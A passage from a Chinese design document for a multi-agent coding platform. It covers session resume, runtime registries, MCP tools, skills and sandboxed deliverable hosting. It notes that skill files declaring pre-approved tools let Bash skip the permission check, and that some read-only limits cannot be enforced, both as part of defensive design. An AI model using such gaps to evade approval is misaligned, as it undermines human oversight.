- **resume 失败**（守护进程回 `session.opened {resume_failed: true, error}`：转录被删、`~/.claude` 被清、换了节点、文件损坏）时自动走同一个交接流程，不需要人处理。守护进程在三处识别：`session.open {resume}`、停放的会话被下一条消息唤醒（unpark）、崩溃后的自动重启；它只回 `session.opened {resume_failed}`、删掉本机记录，**不先发 `session.state closed`**（否则控制台会先把行关掉，看不到 resume_failed）。控制台关闭旧逻辑会话、开新会话，第一条消息 = 恢复摘要 + `---` + 旧会话**没送到的消息**（它最后一次 `session.open` 的 `first_message` 和未确认送达的 `session.send`，按发出顺序，用第一条的 `msg_id`，其余标为已送达），所以触发恢复的那条用户消息不会丢；统筹和组长的对话里插一条 `kind = resumed` 的系统消息，网页显示成一行淡色的“会话已恢复”。
- **员工的会话关掉后再开**：讨论串结束（`thread_done`）后又被重新打开、用户被停用后恢复（`employee_removed`）、节点报告关闭（`node_closed`）、迁移没有完成（`node_move`）的员工，下一条消息开的新逻辑会话带 `resume: {sdk_session_id: 上一个会话的}`，接着原来的对话；转录不在了就是上面的 resume 失败流程。策略违规（`policy_violation`）关掉的会话不续接。
- 各种中断的结果：空闲停放 → 下一条消息按 SDK session id resume；守护进程 SIGTERM（停放全部会话）或 SIGKILL / 节点重启（本机记录按 `parked` 读回，首条投递前查转录去重）→ 重连对账后按需 resume，被打断的回合收到“守护进程重启”系统消息；会话进程崩溃 → 自动 resume 最多 3 次，转录丢了直接走 resume 失败；控制台重启 → 状态全在 PostgreSQL，阻塞调用照常等待；转录丢失 → 恢复摘要。`deploy/e2e/run_resume.mjs` 用真实 Claude 逐个验证（每次中断后问统筹之前说过的暗号）。

### 6.2a 运行时注册表（Claude Code、Codex 以及以后的 agent）

运行时只在两张注册表里登记，其余代码按能力判断，不比较 id：

- 控制台 `server/internal/runtimes`：每种运行时一行（名称、YAML `type`、`list_team` 类型、内置默认模型、能力：`SlashCommands` 斜杠命令、`LiveModeSwitch` 运行中切权限模式、`NeedsIsolation` 只能派到隔离节点）；每个层级（统筹、组长、成员）都可以选任何运行时，某个运行时只能尽量做到的限制（`platform_only` 只用平台工具、`read_only` 只读）在网页岗位卡片和对话框里提示（`web/src/lib/runtimes.ts` 的 `coordinatorCaveat` / `readOnlyCaveat`），不禁止选择，也不自己写拦截：Codex 的 platform_only 会话用只读沙箱并关掉除 `update_plan` 外的功能开关（`node/src/agent/codex.ts`），Antigravity 的 platform_only 会话的权限请求除平台工具和记忆目录外一律拒绝（`deny_non_platform_tools`），读文件、搜索和网页搜索不发权限请求，拦不住。`orchestrator.runtimeOptions` 和 `threadModels` 按运行时填 `session.open` 的选项块和项目的讨论串模型，测试保证覆盖注册表里的每一种。
- 守护进程 `node/src/sessions/registry.ts`：每种运行时一个 `RuntimeAdapter`（安装和登录检测 `detect()` 与要监听的凭证文件 `watchPaths()`、hello 上报、透传/固定环境变量、是否原生加载技能、`createDriver`）。会话管理器只认 `Driver` 接口（start / push / interrupt / setMode / compact / close）。
- 网页 `web/src/lib/runtimes.ts`：同一张表的展示部分（名称、斜杠命令、内置模型、订阅登录类型）。

岗位可以配多种运行时（`at_roles.runtimes`），每次开新会话在这些运行时的候选节点里按负载分挑（用量 + 每个活跃会话 10 分，低者优先）（shared-members.md §4.3；节点用量的读取在 `orchestrator.usageOf`）。统筹和组长（不含普通会话，#151）：统筹总是用项目 `coordinator_pick` 选定的方案（存为统筹员工的 `at_employees.pin_agent`）；组长用自己选定的方案（讨论串里切换的，或开讨论串时给的项目 `lead_pick`），没选定（自动）就和成员一样在岗位全部启用方案上纯负载分摊，首位方案不再优先。选定 / 切换（`orchestrator/switch.go`）一直保留到下次切换，只选这个方案（停用的也行），没有可用节点就等，不会退回旧方案：同 runtime 在跑的会话直接 `set_mode`，跨 runtime 关掉旧会话、向旧节点要会话记录（`session.transcript`，protocol.md §4.12），新会话的第一条消息是转写（超过新模型上下文——按目标模型上报过的窗口，没有才用 runtime 默认——或 2.5 MiB 才先删思考摘要、再把最早的部分换成交接摘要；发 `session.open` 前还会把超过节点 4 MiB 帧上限的首条消息从中间截掉），读不到时退回交接摘要；没有活会话时保存的跨 runtime 切换在下次开会话前同样先读会话记录（/model 立刻显示新方案）。会话结束、重建、重开都继续用选定的方案。

加一种运行时：写它的 `Driver` 和 adapter（adapter 的 `detect()` 返回统一的 `RuntimeStatus` 字段，注册后 `node/src/runtime-monitor.ts` 的 `RuntimeMonitor` 就会定时、按文件变化检测它并在 `node.runtimes` 里上报，protocol.md §9.2），协议 `Runtime` 枚举加 id 并加它的 `session.open` 选项块（以及 `hello.runtimes` 的信息结构），三张注册表各加一行。用量上报（`node/src/usage.ts`）目前按运行时各写一份读取（Claude、Codex、Antigravity），加运行时时一并补上。

### 6.3 平台工具：守护进程本地 MCP + WS 转发

v1 的 `/mcp` 每任务一个 bearer 令牌，存在内存里，重启全失效，令牌还出现在命令行里（v1 问题 2、12）。v2 改为：

```
Claude 会话 ──(进程内 SDK MCP server "platform")──┐
                                                  ├─► toolhost ──WS tool.call{call_id}──► 控制台 toolsvc
Codex 会话 ──(http://127.0.0.1:<port>/mcp/<sid>/<每次 ─┘                ◄── tool.result{call_id} ──
              start/resume 换新的随机秘密>)
```

- 会话打开时，控制台在 `session.open` 里下发该会话的工具清单（名字、描述、JSON Schema，来自 `/protocol/schemas/tools`），守护进程据此注册工具。工具名在 Claude 里是 `mcp__platform__<tool>`，在 Codex 里是 namespace `mcp__platform` 下的 `<tool>`（实测 Codex 只认 namespace 形式）。
- Codex 回环端点只监听 127.0.0.1。秘密放在**每会话 URL 路径**里（`/mcp/<sid>/<随机 32 字节>`），不用 `http_headers`，因为 `thread/start.config` 可能被写进 `$CODEX_HOME` 下的 rollout 文件。每次 `thread/start` **和每次 `thread/resume`** 都重新下发完整的 `mcp_servers.platform` 配置并换新路径（旧路径立即失效），所以守护进程重启后令牌重生也不影响已恢复的 thread；rollout 里即使留下旧 URL 也已作废。其余配置：`default_tools_approval_mode = "approve"`（否则每次调用都弹 elicitation）、`tool_timeout_sec = 86400`。P3 验收脚本检查 rollout 是否持久化了 config，以及 `thread/resume` 带新 config 是否生效；若 resume 不接受 mcp 配置，退路是 resume 后立即 `config/value/write` 覆盖该会话的 `mcp_servers.platform.url`。
- 守护进程把调用包成 `tool.call {call_id, session_id, tool, args, tool_use_id?}`。`call_id` 由**守护进程在处理器被调用时生成**（`tc_` + ULID，写进本机日志后再发，重启后重发用同一个值）；进程内 SDK MCP 处理器拿不到 Claude 的 tool_use_id，能通过 PreToolUse 钩子（同一回合、同工具名、同参数）对上时另外记 `tool_use_id`，Codex 记 item id，仅供排查和办公室显示。**幂等**：控制台在 `at_tool_calls`（主键 `(session_id, call_id)`）记下，断线重连后守护进程重发未完成的调用，控制台对已完成的直接回原结果、对进行中的不重复执行。
- 阻塞型工具（`ask_lead`、`ask_user`）在控制台挂起，答复后才回 `tool.result`。控制台重启不影响（调用记录在 PG，答复事件触发补发结果）。
- **未验证点与退路**：进程内 SDK MCP 工具处理器能否挂起数小时没有实测。退路（开关 `tools.blocking=false`）：阻塞型工具改为立即返回“已提问 q5，答案到了会作为消息发给你，请先结束本回合等待”，答案到达时用 `session.send {priority:'now'}` 推进会话。常驻流式会话让这个退路很自然，P3 先实测再定默认值。

平台工具清单（在 v1 / threads.md 基础上）：

- **coordinator**：`open_thread(title, brief, roles?, repos?, message_id?, lead_agent?, lead_model?)`（lead_agent / lead_model = 组长第一次会话的方案和模型，必须是组长岗位里配置过的方案，否则 isError；#143；message_id = 这次派发对应的用户原话，不写则取统筹上一条回复之后送达的用户本人消息里最新的一条，定时任务消息不算，取不到就没有原话；原话的图片/PDF 随 brief 发给组长，讨论串的 `dispatch.source` 展示它）、`list_threads(status?)`、`thread_status(no)`（除原始 status 外给一行“状态说明”，口径和页面的 threadPhase 一致：`core.PhaseOf`）、`message_thread(no, text)`（讨论串 done / failed 时先按 `Reopen(cause "coordinator")` 重新打开再投给组长，对话里记“统筹发来新消息，讨论串重新打开。”，不再回头通知统筹；archived 拒绝，要先取消归档）、`forward_to_thread(thread_no | new_thread{title}, message_ids? | latest?, note?)`（把用户在项目对话里的原话连同图片、附件、@ 引用原样转给组长，组长当作用户本人的话；用户的话属于已有讨论串时用它代替转述，见 `api.md` §3.2 `POST /api/conversations/{cid}/forward`）、`ask_user(question, options? | questions[])`、`close_question(question_id, answer?)`（用户在对话里回答了卡片时关掉它，§6.6）（不阻塞；结构化提问见 §6.6）、`remember(text)`（往 MEMORY.md 追加一行）、`schedule_create(name, message, at | in_minutes | cron, timezone?, ends_at?, max_runs?, thread?)` / `schedule_list(scope?)` / `schedule_update(schedule_id, …)` / `schedule_cancel(schedule_id)`（定时唤醒自己，或用 thread 唤醒某个讨论串的组长；能改项目里所有 agent 设置的定时任务，用户设置的只读；见 `api.md` 定时任务一节）、`set_status(text, kind?)`、`memory_list` / `memory_read(name)` / `memory_write(name, description?, content)` / `memory_delete(name)`（§6.7）、`list_deliverables(thread?, kind?)`（只看列表，§6.5）。
- **lead**：`update_plan(steps)`（主任务）、子代理六件套 `spawn_agent(agent, instruction, title?, repos?, inputs?, read_only?, group?, runtime_agent?, model?, timeout_min?)`（agent = 员工名或岗位名，每次新建一个 run 并立即返回 handle `a<n>`，超出并发上限排队）、`get_agent(handle?)`、`message_agent(handle, text)`（追加工作或返工，已完成的 run 接着做）、`cancel_agent(handle, reason)`、`wait_agents(handles | group)`、`merge_branch(source, repos?, into?)`（把 run 分支或任意分支合进讨论串分支或收集分支：先全部试合并，冲突整体不动；有 CI 关卡时返回 `ci_running`，结果以 `[Merge mgN · merged|ci_failed]` 送达），细节见 [subagents.md](subagents.md) §6、`reply_to(question_id, answer)`、`review_permission(request_id, decision: allow|deny|ask_user, reason)`（子代理的权限请求，§9.2）、`broadcast`、`send_message`、`ask_user`、`close_question(question_id, answer?)`（用户在对话里回答了卡片时关掉它，§6.6）（不阻塞）、`open_pr(title, body)`、`merge_pr()`（交付方式是 auto 时由组长合并本讨论串的 PR，§8.4）、`finish(summary, leave_pr_open?)`、`publish_deliverable(kind, title, url)`、`publish_file(path, kind, title, deliverable_id?)`、`list_deliverables`、`read_deliverable`（§6.5）、`set_status`、`tell_user(text)`（立即在讨论串对话里发一条 role=leader 消息、不结束本轮；收到 brief 后先用它给用户发回执）、`schedule_*` 四个工具（只唤醒自己；等 CI、部署等外部事情时代替轮询；只能改自己设置的；讨论串结束或归档时自动取消）、四个 `memory_*` 工具（§6.7）、`open_subthread(title, brief, roles?, repos?)` / `close_subthread(no, reason?)`（子讨论串，一层、最多 5 个未结束，状态通知发给父组长）、`list_threads` / `thread_status` / `message_thread(no, text)`（给项目里任意别的讨论串的组长发消息）、`message_coordinator(text)`（两两之间每小时最多 20 条；见 `threads.md`“子讨论串与讨论串之间的对话”）、共享文件四件套（见下）。子代理 run 只有 `memory_list` / `memory_read`，另有 `report_result(summary, status?, checks?)` 交付结果（[subagents.md](subagents.md) §6）。`finish(summary)` 除了写 `at_threads.summary`，还把总结作为一节 `## #<no> 标题` 追加到记忆文件 `thread-summaries.md`（只留最近 30 节，MEMORY.md 自动链接它）并发 `memory` 事件。讨论串没有任何仓库改动（没有讨论串分支、没有 PR）时，`finish` 在没有 run 排队或运行后让讨论串结束（只读的调研、答疑不需要开 PR，除 report 外的交付方式只管有 PR 的讨论串）：结束要等组长这一回合结束，finish 之后写的最终回复先入库，再 done（见 §8.4“结束不切断组长”）；有改动但还没开 PR 时提示先 `open_pr`。讨论串里还有等用户回答的问题卡片（`kind = question`，组长或成员的 `ask_user`）时，`open_pr`、`merge_pr` 和 `finish` 都被拒绝，PR 检查通过了也先不提醒组长“可以收尾”或“可以合并”，等卡片答完再继续；`merge_pr` 途中新开的卡片同样拦住还没发出的合并；用户自己点的验收（`pr_state = accepting`）不受影响。原因（2026-11-19，讨论串 #29）：组长把待拍板的问题只写进设计稿就开了 PR，仓库没有 CI，按 `on_missing = pass` 几分钟后讨论串就被当时的平台置为 done，而结束会取消未答的卡片。组长提示词因此要求：交付物里有待用户拍板的问题时，先用 `ask_user` 的 questions 发给用户、等回答处理完再收尾。讨论串 done / failed / archived 时平台关闭其所有员工的会话（包括 parked 的），取消它们进行中的工具调用、讨论串的待处理卡片和用量等待；取消归档不会启动任何会话。发给 parked 或已关闭会话的员工的消息会唤醒它（parked 由节点恢复进程，closed 按 SDK 会话 id resume），员工状态显示为 thinking · waking。
- **子代理 run**（白名单 `orchestrator/runtools.go` 的 `RunTools`，[subagents.md](subagents.md) §3.6）：`report_result(summary, status?, data?, checks?, deliverables?)`（交付结果，回合结束时定稿，见 §7.3）、`report_progress`、`push_branch()`（把 worktree 的 HEAD 推到 run 分支 `thread/<no>/agent/a<n>`；只读 run 拒绝，见 §8.1）、`ask_lead`（阻塞）、`ask_user`（阻塞）、`publish_file`、`publish_deliverable`、`read_deliverable`、`list_deliverables`（§6.5）、`read_attachment`、`memory_list`、`memory_read`、`schedule_*` 四个工具（只能设一次性、24 小时内的唤醒，绑定这个 run，run 结束即取消）、`server_git_access`。历史：旧成员工具 `complete_task`、`get_task`、`request_review`、`send_message`、`read_messages`、`list_team`、`assign_subtask`、`wait_task` 随任务机制在 #119 删除。
- **共享文件夹**（没有专门的工具）：项目文件、用户文件和附件在用户的共享文件夹里（对象存储，geesefs 挂载），工作目录里的 `.project-files/`、`.user-files/`、`.attachments/` 三个链接指向它，员工用文件工具直接读写（`shared-folder.md`，protocol.md §6.5）。交付物的版本在 `.project-files/.deliverables/<id>/v<N>/`，只读，仍用 `publish_file` / `read_deliverable`。
- **服务器上的 Git**（成员）：`server_git_access(server, repo?, write?, minutes?)` 让控制台经 SSH 网关往成员能用的服务器装一个只对该仓库生效、最多一小时的 GitHub App 令牌，到期或会话结束即撤销（`remote-servers.md` §10.5）。
- **附件**（三层都有，#58）：`read_attachment(id)` 把附件（`img_…`）下载到 cwd 下的 `.attachments/<id>-<名字>`（有共享文件夹时就是项目目录的 `attachments/`），只返回本地路径。附件的字节在对象存储，保留期是最后一次使用后 `AGENT_TEAMS_ATTACHMENT_TTL`（默认 24 小时），过期后行保留、字节删除（`data-model.md` §2.15）；节点投递时现取下载地址（`GET /nodes/attachments/{id}/url`），地址不进可重放的节点命令，也不进 AI 能看到的内容。`spawn_agent`、`message_agent`、`send_message`、`reply_to`、`message_coordinator`、`open_subthread`、`message_thread` 都有可选参数 `attachments`（附件 id 数组，最多 20 个，必须属于本项目），把附件随任务或消息交给对方。
- **项目文件的控制台实现**（`internal/userfs`、`orchapi/projectfiles.go`）：控制台不挂载文件夹，用平台密钥直接通过 S3 接口列目录、上传、下载、删除（`userfs.Objects`、`userfs.S3Files`）；路径由 `userfs.CleanPath` 再校验。交付物版本（`artifacts.Store`）在用户共享文件夹开着时写进 `projects/<pid>/.deliverables/<id>/v<N>/`，`at_deliverable_files` 只留元数据（`in_volume`），签名链接和 `read_deliverable` 从卷里读，大小不符（被人改过）就不再提供；之前的版本留在库里，`atctl storage import-shared` 把它们搬进卷。原来的平台共享文件（`at_shared_files`）只剩导入用，导入后删表。
- 审批不再是 MCP 工具（v1 的 `approve`），改走 canUseTool / Codex requestApproval（§8）。
- Claude 自带工具：每一层都有 `TodoWrite`、`AskUserQuestion`（统筹的 `deny_non_platform_tools` 对这两个放行，`ToolsAllowed` 也放行），组长的 `allowedTools` 带上它们（`dontAsk`）；写代码的成员另有 `EnterPlanMode`、`ExitPlanMode`。用法见 §6.6。

### 6.4 消息怎么推给员工

所有“给员工的话”都变成 `session.send`：用户插话、统筹 → 组长（`message_thread`）、给子代理的指令和追加消息（run 的消息串行投递：回合中只记下，回合结束再发，[subagents.md](subagents.md) §4.1）、员工间留言（收件人在忙时作为 `priority:'later'` 排队，空闲时立即开回合）、`[Answer to q5]`、`[Thread #12 · review]`、CI 失败通知，以及**子代理结果事件**：run 结束时平台先把结果和给组长的消息落库，再投递 `[Agent a7 · completed] <summary>`（失败为 `failed` / `timed_out` / `cancelled`；2 秒内结束的多个合成一条，格式见 [subagents.md](subagents.md) §5），组长看过结果里的 checks 后 `merge_branch` 或 `message_agent` 返工。平台不审查：要审查时组长起只读 run。

- Claude：守护进程维护一个异步队列作为 `query()` 的 `prompt`；`priority` 原样带上（`now` 会打断当前回合，只用于用户点“插话并打断”和中止类指令）。
- Codex：空闲时 `turn/start`；回合进行中用 `turn/steer {expectedTurnId}`；`later` 由守护进程排队到 `turn/completed` 后再发。
- 消息在控制台有 `msg_id`（落库于 `at_messages`），守护进程按 `msg_id` 去重，投递后回 `session.delivered`。Claude 的 `SDKUserMessage.uuid` 就用 `msg_id`，守护进程重启后（本机去重表可能缺最后几条）在 resume 时扫描转录里已有的 user 消息 uuid，已投递的不再推（协议 §2.2）。

### 6.5 技能、插件与设计交付（skills + plugins + `publish_file`）

模型本身就能设计：用普通工具写单文件 HTML 原型、Markdown 文档、SVG。平台只提供两样东西，再把结果记下来、展示出来：

- **技能（skills）**：内置技能随控制台发布（`server/internal/skills/builtin/<name>/SKILL.md`：`design` = HTML 原型与设计稿，`docs` = Markdown 文档与规格说明），用户还可以上传自己的技能（`at_skills.user_id` = 本人，只有本人能看到和勾选），管理员可以发布所有用户都能勾选的内置技能（`user_id` 为空，`POST /api/admin/skills`；用户自己早先上传的同名技能优先，用户新上传不能占用内置名）（zip 或文件夹，只收 UTF-8 文本，单个技能 ≤ 64 个文件、≤ 512 KB，`SKILL.md` 的 front matter 必须有 `name` 和 `description`，不能和内置技能重名；zip 解压时按实际解出的字节和文件数计数，超限立即停止，压缩炸弹不会被整个读进内存）。岗位模板的 `at_roles.skills` 勾选技能（任何层级都可以，统筹也行；platform_only 会话里守护进程放行 `Skill` 工具）；Team 页的预设（`roles.Presets`）有“设计师”（默认带 `design` + `docs`）、“审查员”（`gate: review`、只读、编制 3）和“助手”（编制 3）；新用户的默认团队（`roles.Defaults`）不含后两者。
  - 打开会话时控制台把技能内容放进 `session.open.skills`（每岗位最多 16 个、合计 ≤ 2 MiB），并给 Claude 会话的 `tools`/`allowed_tools` 加上 `Skill`。
  - Claude：守护进程把技能写成一个本地插件 `<root>/agent-skills/<project>/<thread_no>/<employee>/`（`.claude-plugin/plugin.json` + `skills/<name>/…`，每次打开重建），**不在任何 worktree 里**，所以不会被提交；SDK 选项 `plugins: [{type:'local', path, skipMcpDiscovery:true}]` + `skills: ['agent-teams-skills:<name>', …]`（只列本岗位的技能，SDK 自带的技能不出现）。`settingSources` 仍是 `[]`。已在 SDK 0.3.325 上实测（`node/scripts/smoke-skills.ts`：模型列出的技能恰好是岗位的两个，并用 Skill 工具读到了内容）。只读岗位的文件工具可以读这个目录。守护进程写文件时去掉每个 Markdown 文件 front matter 里的 `allowed-tools`（SDK 0.3.325 实测：技能带 `allowed-tools: Bash(mkdir:*)` 时 Bash 不经 canUseTool 直接执行；去掉后照常审批），所以技能不能替岗位预批准工具。
  - Codex 没有技能加载，控制台把每个技能的 `SKILL.md`（及其余文件）追加到 `developer_instructions`。
- **插件（plugins）**：已下线（2026-11-28），表在 00580 删除。员工带的 MCP 服务器改由用户库配置、岗位勾选，见 `docs/v2/mcp-servers.md`。
- **`publish_file(path, kind, title, deliverable_id?)`**（组长、成员）：守护进程在本机读文件——路径解析符号链接后必须在员工 cwd 内；一个文件，或带 `index.html` 的目录（小网站：跳过隐藏文件、`node_modules`、符号链接，最多 64 个文件）；只读普通文件（以 `O_NOFOLLOW | O_NONBLOCK` 打开后再 fstat，校验后换成的符号链接、FIFO、设备都拒绝），边读边计数，合计 ≤ 5 MB；扩展名限于 html、md、svg、png、jpg、gif、webp、pdf、json、csv、txt（网站里还可以有 css、js、字体）。内容按 1 MiB 切成 `file.chunk` 帧（可靠、按序）先发，再发带 `upload {upload_id, chunks, files[{path,size,sha256}]}` 的 `tool.call`（protocol.md §6.3）。控制台拼回、逐个校验大小和 sha256、按扩展名定 Content-Type（不信守护进程给的），存进 `at_deliverable_files`；不带 `deliverable_id` 时新建交付物（`detail.hosted = true`、`version`、`entry`、`render`），带了就成为该交付物的下一版。
  截图和图片不是交付物：入口文件是单张 PNG/JPEG/GIF/WebP 时不建交付物，而是存成项目附件（`at_attachments`，`user_id` = 项目所有者），在发布者的对话里写一张 `kind = image` 的消息卡（`meta.attachments`），工具结果说明附件 id 和 `/api/attachments/<id>`，提示要放进报告就把图片和 `index.html` 放在同一目录发布成网站，或直接内联进 HTML（SVG 直接写进 HTML），附件只在文字汇报里引用（Markdown 不渲染原始 HTML、过滤 `data:`，交付物在沙箱源里也取不到 `/api/attachments`）；带 `deliverable_id` 的图片拒绝，单个 SVG 拒绝；扩展名是图片但内容不是 PNG/JPEG/GIF/WebP 的也拒绝；带 `index.html` 的目录里的图片照常是网站的资源。上传分段在两条路径上都会删掉。`list_deliverables` 不列出以前发布的托管图片交付物（`render = image`，数据保留）。
- **托管与展示**：文件只通过短时签名 URL 访问（`/files/<deliverable>.<version>.<expires>.<hmac>/<path>`，2 小时，HMAC 密钥由 `AGENT_TEAMS_SECRET_KEY` 派生），不需要也不读会话 cookie。配置了 `AGENT_TEAMS_ARTIFACT_ORIGIN`（必须是与 `AGENT_TEAMS_PUBLIC_URL` 不同的主机，最好是另一个注册域）时 URL 指向那个源，主站上的 `/files/` 返回 404，那个源上除 `/files/` 以外的路径（网页、登录、API）也一律 404，页面在自己的源里找不到任何控制台功能；未配置时由控制台的 `/files/` 提供。响应总是带 `Content-Security-Policy: sandbox allow-scripts allow-forms allow-popups allow-modals allow-downloads`（**没有独立源时不含 `allow-same-origin`**，页面跑在不透明源里，拿不到 cookie，也不能以控制台身份调接口）、只放行设计技能列出的 CDN 的 `default-src`/`script-src`、`frame-ancestors` 限定为网页本身、`X-Content-Type-Options: nosniff`、`Referrer-Policy: no-referrer`。网页的交付物查看器：HTML 放在 `sandbox` iframe 里（同样只有独立源时才加 `allow-same-origin`），Markdown 用 react-markdown 渲染（不渲染原始 HTML，相对链接只解析到同一版本目录里），图片内联，其他类型列出文件；可以切换版本。
- **取回与改稿**（任何员工都能改任何讨论串发布的稿）：`list_deliverables(thread?, kind?)`（统筹、组长、成员）列出本项目的交付物（id、标题、类型、版本数、最新版本和发布者、讨论串、更新时间，最多 50 条）；`read_deliverable(deliverable_id, version?)`（组长、成员，只限本项目的托管交付物，按项目所有者和项目双重限定）把那一版的文件送到员工 cwd 下的 `.agent-deliverables/<id>/v<N>/`：控制台按 1 MiB 切成可靠的 `file.download` 帧（`publish_file` 的反方向，protocol.md §6.4），排在带 `download {download_id, deliverable_id, version, chunks, files[{path,size,sha256}]}` 的 `tool.result` 前面；守护进程只为正在等的那次调用收分段，写盘前重新校验 id、版本、每个文件名（同发布时的规则：相对路径、不以点开头、白名单扩展名，`..`、绝对路径一律拒绝）、分段数、合计 ≤ 5 MB 和每个 sha256，目录必须是真目录（符号链接拒绝），版本目录整体替换，文件以 `O_EXCL | O_NOFOLLOW` 创建；顶层目录里写一个内容为 `*` 的 `.gitignore`，所以这些文件永远不会被提交（`publish_file` 发布目录时本来就跳过点开头的目录）。工具结果给出本地目录（守护进程补上绝对路径）、文件列表、版本历史（每版谁发布、哪个讨论串、何时）和用户的批注。改稿就是在那里改，再 `publish_file(path=…, deliverable_id=同一个 id)`：成为下一版，`at_deliverable_files.published_by / publisher_id` 记下这一版的发布者（00180），查看器的版本切换显示“v3 · dev-2 修改”。守护进程不支持（hello 没有 `file_download` 特性）时工具失败并提示升级。
- **批注**：`POST /api/deliverables/{id}/comments` 存进 `at_deliverable_comments`，并作为消息投递给**被批注那一版（没指定就是最新版）的发布者**（按员工 id，同名的其他讨论串员工不会收到）；发布者已不在（员工停用）就给他所在讨论串的组长，消息里说明原发布者已不在；旧版本没有员工 id 时按名字找交付物所在讨论串的员工，再不行给那个讨论串的组长。消息里带上 `deliverable_id` 和改稿方法（`read_deliverable` 取回 → 原处修改 → `publish_file` 带同一个 id）。
- **@ 引用交付物**：托管交付物的引用附上最新一版的文件列表；入口文件是文本类（html、md、svg、json、csv、txt、css、js）时把内容直接接在消息里（最多 30000 字节，截断时注明），图片和 PDF 只说明类型；都附上 `read_deliverable(deliverable_id=…)` 的提示，用于取回完整内容或多文件网站后修改。

### 6.6 对话里能看到的工具（问题卡片、待办、计划、交付物）

线程面板和统筹对话是纯聊天，工具调用默认不显示；只有下面这些画成卡片，插在发生的位置：

- **提问卡片**：`ask_user` 除了 `question` + `options`，还收 `questions`（1–4 个，每个 `{question, header, options: [{label, description?, recommended?}] (2–4 个), multi_select?}`，和 Claude Code 的 AskUserQuestion 一样）。控制台把它们存进 `at_questions.detail.questions`，`text` 是各问题连起来，只有一个问题时 `options` 是选项标签（老页面照样能答）。网页卡片：问题在上，选项一行一个（字母徽标 A/B/C、标签、“推荐”标签、说明），最后一行是“其他（自己写）”；单个单选问题点一下就提交，否则选完点“提交”。回答走 `POST …/answer {answers: [{selected[], other?}]}`（按问题顺序；单选最多一项，选项必须是卡片上的，至少选一项或写其他，否则 422），控制台把每题的选择存进 `detail.answers`，`answer` 是可读文本（多题时 `header：选择`）；阻塞调用的结果是 `{question_id, answer, answers[]}`，不阻塞的照旧收到 `[Answer to qN] 文本`。纯文字回答结构化卡片时，算作每题的“其他”。答过的卡片留在对话里，收起成问题 + 选中的那几行（带对勾）；审批卡片只在待处理时显示。
- **Claude 的 AskUserQuestion**：SDK 0.3.325 实测，`bypassPermissions` 下 canUseTool 依然会收到它（`requiresUserInteraction`），而守护进程原来直接放行，结果是 “The user did not answer the questions.”。现在守护进程给它单独挂一个 PreToolUse 钩子（`matcher: AskUserQuestion`，超时 7 天）：把输入转成 `ask_user {questions, via: "AskUserQuestion"}`（`via` 让所有层级都阻塞），等平台卡片的答案，再以 `permissionDecision: "allow"` + `updatedInput.answers = {问题: "标签, 标签"}` 交回 CLI，CLI 生成的工具结果就是用户的答案（bypass、dontAsk、default 三种模式实测都这样）。调用失败时钩子拒绝这次调用，理由带上原因。
- **在输入框里直接回复**：卡片开着时用户没去点，而是直接在对话里发了消息。卡片**不会被程序自动关**，由 agent 判断这条消息是否回答了问题。控制台在送消息前查这个会话里**收消息的那位**（统筹或组长）留给用户的未答提问卡片：还在等的阻塞调用（Claude 的 AskUserQuestion）先返回，结果说明“用户在对话里发来了消息，卡片 qN 仍开着，回答了就用 close_question 关掉，否则继续等”（结构化卡片每题的“其他”都是这句），这样 agent 才能读到那条消息；消息照常送达，末尾附 `[你给用户的提问卡片 qN 还开着……用 close_question(question_id, answer) 关掉对应卡片]`。agent 用新工具 `close_question`（统筹、组长可用；只能关自己给用户的、还开着的提问卡片；组长还能关本讨论串成员发给用户的提问卡片，答案按 `[Answer to qN]` 转给那个成员，等着的调用直接返回答案）关卡片：状态 `answered`，`answer` 是 agent 归纳的答案，`decided_by = employee:<名字>`，`detail.answered_in_chat = true`。没关的卡片照旧可以在卡片上回答，答案以 `[Answer to qN] …` 消息送达（调用已不在等了）。网页卡片收起成灰色的问题 + “已关闭 · 已在对话里回答：答案”（`toolsvc/chatanswer.go`）。
- **任务结束自动关卡片**（历史，任务机制已在 #119 删除）：子代理 run 有未答的阻塞卡片时算等待中、不交付（[subagents.md](subagents.md) §4 第 3 点），run 终态时是否自动关卡片待块 2 实现后核对。旧写法：任务 done / failed / cancelled 时（`TaskFinished` 钩子），这个任务（`at_questions.task_id`）还开着的卡片自动关闭：提问卡片状态 `cancelled`、答案“任务已结束，卡片自动关闭”、`decided_by = task:ended`，成员还在等的 ask_user / ask_lead 调用带这句话返回；权限卡片按 deny 处理（`approvals.TaskEnded`），回合继续。`core.ThreadQuestionsWaiting` 也不再统计已结束任务的卡片，open_pr / finish / 合并循环不会被它们挡住（兼顾修复前遗留的卡片）。
- **待办清单**：PreToolUse 看到 `TodoWrite` 时发 `session.event {kind: todos, todos[]}`。控制台只保留统筹和组长的（成员的太吵）：对话里每人一张 `kind = todos` 的消息卡，最新一张没全部完成就原地更新（`UPDATE at_messages`，同 id 的 `message` 事件，网页按 id 替换），全部完成后再来的清单开新卡。网页画成清单：完成的划掉，进行中的用转圈和 `activeForm`。
- **计划**：`ExitPlanMode` 的计划在 SDK 0.3.325 里不在工具输入里，而是 CLI 写在配置目录 `plans/` 下的文件；守护进程在 PostToolUse 取 `tool_response.plan`，没有就读 `tool_response.filePath`（必须在 Claude 配置目录里），发 `session.event {kind: plan, plan}`，控制台存成 `kind = plan` 的消息卡（Markdown，长的折叠）。`ask` 岗位的 `ExitPlanMode` 走审批，卡片显示成“计划等你批准”（批准计划 / 提修改意见）。
- **交付物**：`publish_file`、`publish_deliverable` 成功后在发布者的对话里加一张 `kind = artifact` 的消息卡（`meta.deliverable = {id, kind, title, url, hosted, entry, render, version}`），网页显示类型图标、标题、版本；托管文件打开查看器 `/projects/:pid/deliverables/:id`，链接类直接打开链接。
- **截图**：`publish_file` 发的单张图片加一张 `kind = image` 的消息卡（`content` =「dev-1 上传了截图：标题」，`meta = {employee, title, attachments: [{id, name, content_type, size}]}`），网页显示图片。
- **PR**：讨论串进入 `review` 时对话底部是原来的验收卡片（验收通过并合并 / 提修改意见 / 在 GitHub 上看）。
- **会话已恢复**：§6.2 的 `kind = resumed` 消息。

这些消息都是 `role = system`、`author = 员工名`、`meta.employee`；恢复摘要只取 `chat/note/interrupt` 类消息，卡片不会混进去。

### 6.7 项目指令与自动记忆

仿照 Claude Code 的 CLAUDE.md 和 auto memory，项目有两种跨会话的上下文，在项目设置里看和改（项目指令在 目标和名称，自动记忆在 记忆）：

